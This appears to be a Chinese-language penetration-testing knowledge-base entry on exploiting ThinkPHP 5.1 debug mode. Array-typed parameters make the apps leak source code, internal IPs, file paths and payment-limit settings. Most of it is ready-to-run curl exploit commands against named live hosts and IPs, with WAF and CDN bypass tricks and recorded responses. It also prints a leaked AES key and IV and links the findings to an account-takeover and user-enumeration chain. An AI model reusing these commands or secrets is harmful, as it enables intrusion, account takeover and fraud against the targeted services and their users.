# ThinkPHP5 app_debug 调试页源码窗口：数组参数一击回吐控制器源码 + 内网拓扑 + 配置真值

## 前置条件 / 适用面
- 目标为 ThinkPHP 5.1.x 应用，且 `app_debug=true`（生产调试模式未关闭）。
- 命中端点必须是「把请求参数读进 trim() / strlen() / 算术表达式 / 类型化形参」的控制器动作（金额、手机号、token、昵称这类读点最常见）。
- 无需任何 token / Cookie / 认证，纯 GET/POST 即可。
- 同一套内网后端常被多个公网宿主/端口复用（同一 `mdproject/proxy_api` 部署），换域名或换回源 IP 往往仍命中，可用来证明「同后端」。

## 原理
数组型参数（`?money[]=1` / `name[]=x` / `token[]=x` / `give_nick_name[]=a`）使 `trim($x)`、`strlen($x)`、算术比较或 `array $x` 类型形参收到 array → PHP Warning/TypeError → ThinkPHP 异常处理器把 Warning 渲染为完整调试页（HTTP 500，约 32–36KB），回吐：
- 出错行上下文约 20–30 行源码 + 完整 Call Stack（含实参原样打印）；
- 环境表：DOCUMENT_ROOT / SCRIPT_FILENAME / SERVER_ADDR / REMOTE_ADDR / SERVER_SOFTWARE / HTTP_X_FORWARDED_FOR 完整链。

注意：**并非所有端点都触发** —— 参数只被存库、不进 trim/算术的端点（如 `recharGing?money[]=1`）返回 200 无窗口。先多端点扫，再下结论。
另一个关键技巧：**同一个端点，换参数类型可以把异常推到不同文件的窗口**。例如 `getPayChannel` 正常形状在 Pay.php 内部抛 ArrayIndex（读 56-74），把 `token` 传成数组后 `$cusData` 变 null，异常前移到 `Pay.php:86` 调用处的公共函数 `getSelectPayWay()`（读 common.php 1228-1246）。

## 复现命令（替换 HOST / PORT）
```bash
UA="Artemis-Research-Contact"

# ① 数组参数触发源码窗口（主锚点）
curl -sk --noproxy '*' -A "$UA" \
  "https://HOST:PORT/actForPhone/tixianForPhone?money%5B%5D=1" \
  -o out.body -w '%{http_code} %{size_download}\n'
# 期望：500 / 32809~33560 上下；body 含
#   <div class="message">[8] ErrorException in Bank.php line 710</div>
#   以及 line-704 ~ line-731 源码、Call Stack 绝对路径
#   /www/wwwroot/<app>/proxy_api/application/api/controller/Bank.php

# ② 第二触发点：banktype=3 落入定义缺失分支（稳定第二窗口，可读 713-731 行）
curl -sk --noproxy '*' -A "$UA" \
  "https://HOST:PORT/actForPhone/tixianForPhone?money=1&banktype=3" \
  -o out2.body -w '%{http_code} %{size_download}\n'
# 期望：500 / ~33900；[8] ErrorException in Bank.php line 722「未定义变量: sysMinMoney」

# ③ ④ 无 token 枚举配置真值（金额阈值先于身份门）
curl -sk --noproxy '*' "https://HOST:PORT/actForPhone/tixianForPhone?money=1&banktype=1"
# → {"status":"_0001","message":"提现金额不能小于100元"}   (sysWithDrawalLimit 真值 100)
curl -sk --noproxy '*' "https://HOST:PORT/actForPhone/tixianForPhone?money=1&banktype=2"
# → {"status":"_0001","message":"提现金额不能小于1500元"}  (alipayWithDrawalLimit 真值 1500)
# ⑤ 上界与下一道门
curl -sk --noproxy '*' "https://HOST:PORT/actForPhone/tixianForPhone?money=50001&banktype=1"
# → 「提现金额最高为50000元」
curl -sk --noproxy '*' "https://HOST:PORT/actForPhone/tixianForPhone?money=50000&banktype=1"
# → 「请选择提现方式」  ← 说明金额门先过、身份门在后
```

## 判据
- 500 + `[8] ErrorException in Xxx.php line NNN` + line-(N-9)~(N+21) 源码 + Call Stack
  ⇒ app_debug 开且命中读点，源码窗口成立。
- 200 + 业务 JSON 阈值文案 ⇒ 校验顺序为「金额阈值先于身份门」，
  可在无凭据下探测资金参数边界并枚举配置真值。
- 源码里 `sysConfigKey('sysWithDrawalLimit') ?? '200-50000-300'` 这类兜底字符串
  ⇒ 得到配置键名清单（后续可枚举 sysConfigKey 其他键）。
- 标量矩阵法确认阈值：同一 banktype 下 money=1/50/99… 逐发落到同一 200 文案（md5 全同）
  ⇒ 该值是硬下限而非随机文案。
- 阴性对照成立（同批其它方法 200/60B 同 md5）⇒ 500 是方法级真实异常，不是网关统一错误页。

## 泄露面清单（资金链路验证的收益）
1. 控制器源码窗口：参数校验顺序、字段名、sysConfigKey 键名
   （见 706/707/711/717/722/723/729 行）。
2. 绝对路径：/www/wwwroot/<app>/proxy_api/application/api/controller/Bank.php，
   DOCUMENT_ROOT=…/public，SCRIPT_FILENAME=…/public/index.php，USER=phpapp。
3. 内网拓扑：SERVER_ADDR=172.31.13.1、REMOTE_ADDR=172.31.13.227（VPC 内地址段）、SERVER_PORT。
4. nginx/1.27.1 精确版本、x-powered-by: PHP/7.1.0。
5. 系统限额配置真值：sysWithDrawalLimit=100、alipayWithDrawalLimit=1500，上界 50000。
6. HTTP_X_FORWARDED_FOR 回显完整代理链。

## 同后端坐实法（多公网宿主时）
```bash
# 对每个候选回源 IP 各发同一发，落盘 body
curl -sk --noproxy '*' --resolve md972.com:9928:20.189.122.89 \
  "https://md972.com:9928/actForPhone/tixianForPhone?money%5B%5D=1" -o a.body -w '%{http_code} %{size_download}\n'
curl -sk --noproxy '*' --resolve md972.com:9928:104.214.177.164 \
  "https://md972.com:9928/actForPhone/tixianForPhone?money%5B%5D=1" -o b.body -w '%{http_code} %{size_download}\n'
# 剔除环境噪声行（HTTP_X_FORWARDED_FOR / REMOTE_PORT / REQUEST_TIME）后比 sha256
grep -v -E 'HTTP_X_FORWARDED_FOR|REMOTE_PORT|REQUEST_TIME' a.body | sha256sum
grep -v -E 'HTTP_X_FORWARDED_FOR|REMOTE_PORT|REQUEST_TIME' b.body | sha256sum
# 相同 ⇒ 两个公网宿主落同一内网后端（同一 php-fpm/docroot 实例）
```

## 失败时的常见原因
- 返回 200 无调试页：该端点参数未进 trim/算术读点（如 recharGing），换端点再试。
- 返回统一友好错误页 / 404 模板：app_debug 已关（APP_DEBUG=false），此路不通。
- 只回 Warning 文本无源码：自定义异常模板或 error_reporting 被压掉，降级为「行号 oracle」继续用。
- WAF 拦截 `[]`：URL 编码为 %5B%5D，或改用 `money[0]=1`；参数里出现单引号也可能被 WAF 直接 403。
- 走 CDN/代理得到 5xx 或 challenge：必须 `--noproxy '*'` 直连回源 IP，或 `--resolve host:port:origin_ip` 绕过 DNS/CDN。
- 用 python 裸 socket 不带 SNI 会 TLSV1_ALERT_INTERNAL_ERROR：改用 curl（带 SNI）。
- 同一 Host 打到不同 IP 响应体积差几十字节：先看是否只是 XFF/REMOTE_PORT/REQUEST_TIME 这类每次变化的行，剔除后 sha256 比对再判同后端。
- 带 Cookie / token 反而拿不到窗口：本组读点多数在身份门之前，带凭据会让流程提前 return，务必保持零凭据。

## 实测环境记录
### 实例 A：20.255.185.243:9009（2026-11-08 19:47–19:50 UTC）
- ① GET /actForPhone/tixianForPhone?money%5B%5D=1 → HTTP 500, 32809B，Bank.php line 710，源码 701-731 + 环境表（SERVER_ADDR=172.31.13.1 / REMOTE_ADDR=172.31.13.227 / nginx/1.27.1）。
- ② ?money=1&banktype=3 → HTTP 500, 33188B，Bank.php line 722。
- ③ ?money=1&banktype=1 → 200 / 61B「提现金额不能小于100元」。
- ④ ?money=1&banktype=2 → 200 / 62B「提现金额不能小于1500元」。
- 反例：GET /actForPhone/recharGing?money[]=1 → 200 / 63B 无窗口（窗口非全端点）。

### 实例 B：md972.com:9928（2026-11-10 20:06–20:14 UTC，task#196 / finding 1566）
- 主窗口：`--resolve md972.com:9928:20.189.122.89` → HTTP/2 500 / 33558B，
  `[8] ErrorException in Bank.php line 710`「未定义变量: banktype」，
  源码 line-704~719 含 `sysConfigKey('sysWithDrawalLimit')??'200-50000-300'` 与
  `sysConfigKey('alipayWithDrawalLimit')??'300-50000'`；
  DOCUMENT_ROOT=/www/wwwroot/mdproject/proxy_api/public、SERVER_PORT=19928、USER=phpapp。
- 第二窗口：`?money=1&banktype=3` → HTTP/2 500 / 33948B，
  `[8] ErrorException in Bank.php line 722`「未定义变量: sysMinMoney」，回吐 line-713~731。
- 配置真值：banktype=1 下限 100 元（money=1/50/99 md5 全同）、banktype=2 下限 1500 元
  （money=1/50/99/100/101/1499 md5 全同）、money=50001 →「最高为50000元」、
  money=50000 →「请选择提现方式」。
- 同后端：`--resolve md972.com:9928:104.214.177.164` 同两组请求 → 500 页 33560B/33951B，
  剔除 XFF/REMOTE_PORT/REQUEST_TIME 4 行后正文 sha256 与 20.189.122.89 完全相同
  （arr 66b7d1d5… len=17405；bt3 25feca1e… len=17634）。
- 证据：/root/artex/data/tasks/196/i67982/（arr_*.body、bt3_*.body、scalar_results.tsv、scalar_matrix.sh）。

### 实例 C：md972.com:9928 /actForPhone 账号链源码窗口（2026-11-10 20:4x–21:0x UTC，task#196 / finding 1600）
同一 app_debug 根因在账号链控制器同样成立，且比资金窗更完整：一次性读到 sendPC / regForPhone / login / forgetPwd 四个方法的参数契约、短信码生成与频控配置、AES 密钥读取方式，以及 getUserByName 的 where 口径。

#### C.1 前置
- app_debug=true；零账号、零 Cookie、零 token。
- `curl -sk --noproxy '*'` + 浏览器/H5 UA，串行 ≥3.2s（低于该节奏易吃 WAF）。
- 目标 https://md972.com:9928（`--resolve` 20.189.122.89 / 104.214.177.164 双宿主；同后端 md5892.com:8072）。
- 两个坑：参数里带单引号会被 WAF 直接 403（304B「403 Forbidden By WAF」）；python 裸 socket 不带 SNI 会 TLSV1_ALERT_INTERNAL_ERROR，必须用 curl。

#### C.2 复现命令（每发落盘 body，逐发看 size）
```bash
B='https://md972.com:9928'
UA='Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36'

# ① sendPC：数组 → Array to string conversion
curl -sk --noproxy '*' -A "$UA" -X POST "$B/actForPhone/sendPC" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'name[]=13900013470&action=1' -o sendPC.body \
  -w '%{http_code} %{size_download}\n'

# ② regForPhone：数组 → trim() expects parameter 1 to be string
curl -sk --noproxy '*' -A "$UA" -X POST "$B/actForPhone/regForPhone" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'name[]=13900013470' -o regForPhone.body \
  -w '%{http_code} %{size_download}\n'

# ③ login：name / password 分别打数组（两个独立读点，窗口不同）
curl -sk --noproxy '*' -A "$UA" -X POST "$B/actForPhone/login" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'name[]=13900013470' -o login_name.body -w '%{http_code} %{size_download}\n'
curl -sk --noproxy '*' -A "$UA" -X POST "$B/actForPhone/login" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'password[]=x' -o login_pwd.body -w '%{http_code} %{size_download}\n'

# ④ forgetPwd：new_password 数组 → strlen() 读点
curl -sk --noproxy '*' -A "$UA" -X POST "$B/actForPhone/forgetPwd" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'name=13900013470&new_password[]=x' -o forgetPwd_np.body \
  -w '%{http_code} %{size_download}\n'

# ⑤ forgetPwd：name 数组 → 查询构造器 Undefined offset（最深窗口，含 where 口径）
curl -sk --noproxy '*' -A "$UA" -X POST "$B/actForPhone/forgetPwd" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'name[]=10000000015&new_password=abc123&code=1234' -o forgetPwd_name.body \
  -w '%{http_code} %{size_download}\n'
```

#### C.3 实测回执（判据基线，可逐项比对）
| # | 请求 | 回执 | 窗口 |
|---|---|---|---|
| ① | sendPC `name[]=&action=1` | 500 / 33982B，`<h1>Array to string conversion</h1>` | Index.php line 67，源码 58–76，trace 内可见 `'limit_num' => 5` |
| ② | regForPhone `name[]=` | 500 / 34270B，`trim() expects parameter 1 to be string` | Index.php line 111，窗口 105–121（参数直接进 trim，无解密步骤 ⇒ 明文手机号契约） |
| ③a | login `name[]=` | 500 / 33708B | Index.php line 439 |
| ③b | login `password[]=` | 500 / 33923B | Index.php line 440，窗口 430–449 |
| ④ | forgetPwd `new_password[]=` | 500 / 34163B，`strlen()` | Customer.php line 319，窗口 310–328 |
| ⑤ | forgetPwd `name[]=` | 500 / 36374B，`Undefined offset:1` | Builder.php line 374 |

判据 = HTTP 500 且 body >33KB 且含「message 行 + 20 行以上源码 + Call Stack + 环境表」；只满足状态码不算。

#### C.4 源码窗口收益（账号链口径）
1. **sendPC（Index.php 58–76）**：`limit_num = config('app.phone_limit_num')` 配置项名 + 运行期真值 5（600s 窗）；验证码生成 `rand(1000,9999)` → 只有 4 位十进制、单窗口 5 次机会，短信因子强度可直接量化。与 kb#1345（响应明文回吐 code）叠加即得「4 位码 + 明文回显 + 5 次/10 分钟」的完整评估。
2. **regForPhone（105–121）**：参数在校验前即进 `trim()`，无任何 decrypt ⇒ 该端点是明文手机号契约（可用于构造注册/占号探测）。
3. **login（430–449）**：`$key = config('app.app_aes_key'); $aes = new \Aes(); $aes->decrypt(...)` → 服务端 AES 密钥从配置读取，与前端硬编码 key/IV（kb#1326：key=l0FwmUSU7iDMNhdL、IV=IOWGygDLuKWmEn7U、AES-128-CBC/PKCS7）对应；窗口还给出解密失败分支与参数顺序。
4. **forgetPwd（Customer.php 310–328）**：真实参数名是 `new_password`（不是 password/phone）；长度 <30、`preg_match` 要求数字+字母、入库前 md5；三段空口令门文案可直接当负控基线。这一条解释了 kb#1345 §9.4 中 97B「密码需要数字与字母组成」撞的是强度门而非验证码校验。
5. **getUserByName 查询口径（user.php:49 ← Customer.php:333 → Builder::parseWhereItem(374)）**：trace 中 where 为 `['AND'=>[['nick_name', ['10000000015']]]]`、field=`nick_name` —— 账号查询以 `nick_name` 为键（非 phone / id），是用户枚举、撞库与「同名/换绑」判定的口径依据。

#### C.5 与其它 KB 条目的关系
- 本条只负责「源码窗口 / 参数契约取证」这一层；实际接管链见 kb#1345（sendPC 明文回码 + forgetPwd 零身份重置 → login 取 token），用户枚举见 kb#1326（login 77B/69B 分叉）。
- 与实例 A/B 的差异：A/B 是 Bank.php 的 tixianForPhone 资金窗（金额阈值、sysConfigKey 真值），C 是 Index.php 账号链 + Customer.php + user.php 查询层；根因、判据、同后端证明方法完全复用，故作为同一条目第 3 实例并入，不另立条目。

#### C.6 证据
/root/artex/data/tasks/196/i68352/：bodies/、bodies2/、bodies3/、bodies4/（六发原始 body）、results.tsv、results2.tsv、results3.tsv（状态码/长度/窗口行号汇总）、parse_debug.py（从调试页抽 message/源码窗/trace 的解析脚本）。

### 实例 D：md972.com:9928 支付渠道窗 + 赠送校验窗（2026-11-10 2x:xx UTC，task#196 / finding 1618）
同一 app_debug 根因，但落点换到 `Pay.php` / `common.php` / `Bank.php` 三个此前未记录的窗口。
**与 kb#773 的关系**：`getPayChannel` 的正常形状发（`Pay.php:56-74` / line 65「未定义数组索引: superior_id」）kb#773 已完整记录，本条不重复取证；增量只在下面两个新窗口。

#### D.1 前置
- app_debug=true；零账号、零 Cookie、零 token。
- `curl -sk --noproxy '*' --resolve md972.com:9928:20.189.122.89`（同后端 md5892.com:8072），浏览器 iPhone UA，串行 ≥3.2s。
- 两个坑（同实例 C）：参数含单引号会被 WAF 直接 403（304B「403 Forbidden By WAF」）；python 裸 socket 不带 SNI 会 TLSV1_ALERT_INTERNAL_ERROR，必须用 curl。

#### D.2 复现命令（每发落盘 body，逐发比 size 与窗口行号）
```bash
B='https://md972.com:9928'
UA='Mozilla/5.0 (iPhone; CPU iPhone OS 16_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148'

# ① 支付渠道窗（正常形状）：回到 Pay.php line 65 源码窗口
curl -sk --noproxy '*' -A "$UA" -X POST "$B/actForPhone/getPayChannel" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'version=36&channel=h5&source=web' -o paychannel.body \
  -w '%{http_code} %{size_download}\n'

# ② 同一端点数组化参数：把异常推进到 common.php 的公共函数
curl -sk --noproxy '*' -A "$UA" -X POST "$B/actForPhone/getPayChannel" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'token[]=x' -o paychannel_arr.body \
  -w '%{http_code} %{size_download}\n'

# ③ 赠送校验窗：verifyUsername + 数组型 give_nick_name
curl -sk --noproxy '*' -A "$UA" -X POST "$B/actForPhone/verifyUsername" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'token=x&give_type=1&give_nick_name[]=a' -o verifyUsername.body \
  -w '%{http_code} %{size_download}\n'

# ④ 同窗第二形状（give_type=2 走昵称分支）
curl -sk --noproxy '*' -A "$UA" -X POST "$B/actForPhone/verifyUsername" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'token=x&give_type=2&give_nick_name[]=a' -o verifyUsername2.body \
  -w '%{http_code} %{size_download}\n'

# ⑤ 阴性对照（必做）：同批其它候选方法应回统一登录门，而不是 500
for m in mySpread MyCoupon awardsNoticce giftGing proxyIndex ajaxUesDetailForPhone; do
  curl -sk --noproxy '*' -A "$UA" -X POST "$B/actForPhone/$m" \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data 'action[]=x&token[]=x' -o "ctl_$m.body" \
    -w "$m %{http_code} %{size_download}\n"
done
```

#### D.3 实测回执（判据基线）
| # | 请求 | 回执 | 窗口 |
|---|---|---|---|
| ① | getPayChannel `version=36&channel=h5&source=web` | 500 / 34480B，`[8] ErrorException in Pay.php line 65`「未定义数组索引: superior_id」 | Pay.php 56–74（含 `$superior_id=(int)$customerFind['superior_id']??0`、`$is_proxy=(int)$customerFind['is_proxy']`、`Db::table('business_customer')`、`Env::get('PROXY_URI')`） |
| ② | getPayChannel `token[]=x` | 500 / 33602B，`[0] ThrowableError in common.php line 1237`「Argument 1 passed to getSelectPayWay() must be of the type array, null given, called in .../Pay.php on line 86」 | common.php 1228–1246 |
| ③ | verifyUsername `token=x&give_type=1&give_nick_name[]=a` | 500 / 34487B，`[2] ErrorException in Bank.php line 1114`「trim() expects parameter 1 to be string, array given」 | Bank.php 1105–1123 |
| ④ | verifyUsername `token=x&give_type=2&give_nick_name[]=a` | 500 / 34443B，同 line 1114 同窗口 | Bank.php 1105–1123 |
| ⑤ | 同批 11 个候选方法（mySpread / MyCoupon / awardsNoticce / giftGing / proxyIndex / ajaxUesDetailForPhone / editUserForWeb / fans / myShareList 等） | 200 / 60B / md5 全同 `361b7b482c54`，body=`{"status":"_4001","message":"登录失效,请重新登录!"}` | 无（方法级 token 硬门） |

#### D.4 新增窗口的收益（照着读源码）
1. **common.php:1228-1246 `getSelectPayWay(array $cusData, array $payData, string $pay_name='')`**
   - line 1230 注释原文：「获取充值返彩活动的返彩金率或支付名称的显示」→ 支付方式选择与充值返彩活动的耦合点被点名。
   - line 1239 `if (empty($cusData)) return $payData['pay_name'];`；line 1242 `$field = getWayTypeField($way_type);`；line 1245 `$fieldName = $cusData[$field]??'';`
   - 收益：得到「返彩金率」取值所依赖的 `getWayTypeField()` / `$cusData[$field]` 映射口径，是后续评估充值返彩与支付渠道选择逻辑的字段级依据（此前只能从前端猜测）。
   - 触发要点：把 `token` 传成数组，使 `$cusData` 变为 null，在 `Pay.php:86` 调用处抛 TypeError 而不是在 Pay.php 内部抛 ArrayIndex，异常点因此前移到公共函数 —— **同一个端点可以打出不同文件的窗口，靠的是把参数类型打错到不同的层级**。
2. **Bank.php:1105-1123 `freeUserDetection()`（赠送对象校验）**
   - 1112 `public function freeUserDetection()`；1114 `$give_name = trim($this->request->param('give_nick_name'));`；1115 `$give_type = (int)$this->request->param('give_type');`
   - 1116 `if (empty($this->request->param('token'))) return ajax_err_return('赠送账户不能为空!');`
   - 1120 `$cus_row = userauth($this->request);`
   - 1121 `if ($give_type==1) {`；1122 `if(!preg_match("/^1[3456789]\d{9}$/",$give_name)) return ajax_err_return('验证账户，必须是手机号！');`
   - 收益：赠送功能的**校验顺序**完整可见 —— `token 门 → give_name trim → give_type 分支 → userauth() → give_type==1 手机号正则 / give_type==2 昵称`。即在任何账号查询之前先做形状校验，说明 `give_nick_name` 是明文契约（不存在加密信封），可作为赠送/转赠链路的参数基线。
3. 两处窗口都零凭据、纯 POST、只读触发，不涉及任何账号操作。

#### D.5 失败时的常见原因（本窗口特有）
- `getPayChannel` 正常形状直接回 200/63B「请求非法,没有用户信息!」：该版本方法体已加空值保护，或 app_debug 已关；先回实例 B 的 `tixianForPhone?money[]=1` 一击判定确认 app_debug 仍开。
- `token[]=x` 只回 500 但窗口仍是 Pay.php line 65：说明该版本 `$cusData` 已非 null（上游已修），换别的数组型参数（如 `channel[]=x`）再试。
- `verifyUsername` 回 200 短 JSON：参数未进 `trim()` 读点（`give_nick_name` 被改写或方法重构），换 `give_nick_name[0]=` 或对 `give_type` 传数组。
- 全部候选方法都回 500：不是方法级异常，而是网关/统一错误页，必须用 ⑤ 的阴性对照（200/60B 同 md5）先校准。
- 携带 Cookie 或 token 反而拿不到窗口：本组读点都在身份门之前，**带凭据会让流程提前 return**，务必保持零凭据。

#### D.6 证据
原始报文逐发落盘 `/root/artex/data/tasks/196/i68706/bodies*/` 与 `results*.tsv`（B01/B02 = getPayChannel 两形状，A11/A15 = verifyUsername 两形状）。全程 `--noproxy '*' --resolve` 直连、未经记录代理，故无 traffic_refs。红线：只读 POST 击发异常，未注册、未登录、未充值、未提交提现单、未触碰真实用户账号与资金。

#### D.7 与 kb#773 的边界
- kb#773 记录的是「`getPayChannel` 正常形状 + pay_config 真实渠道行回吐」这一独立数据面，本条只借用其「Pay.php:65 窗口」作为背景，不重复其 pay_config 取证。
- 本条 D 的独有价值是 `common.php` 公共函数窗与 `Bank.php` 赠送校验窗 —— 前者给出返彩金率的字段映射，后者给出赠送链路的校验顺序，都是此前全库无记录的落点。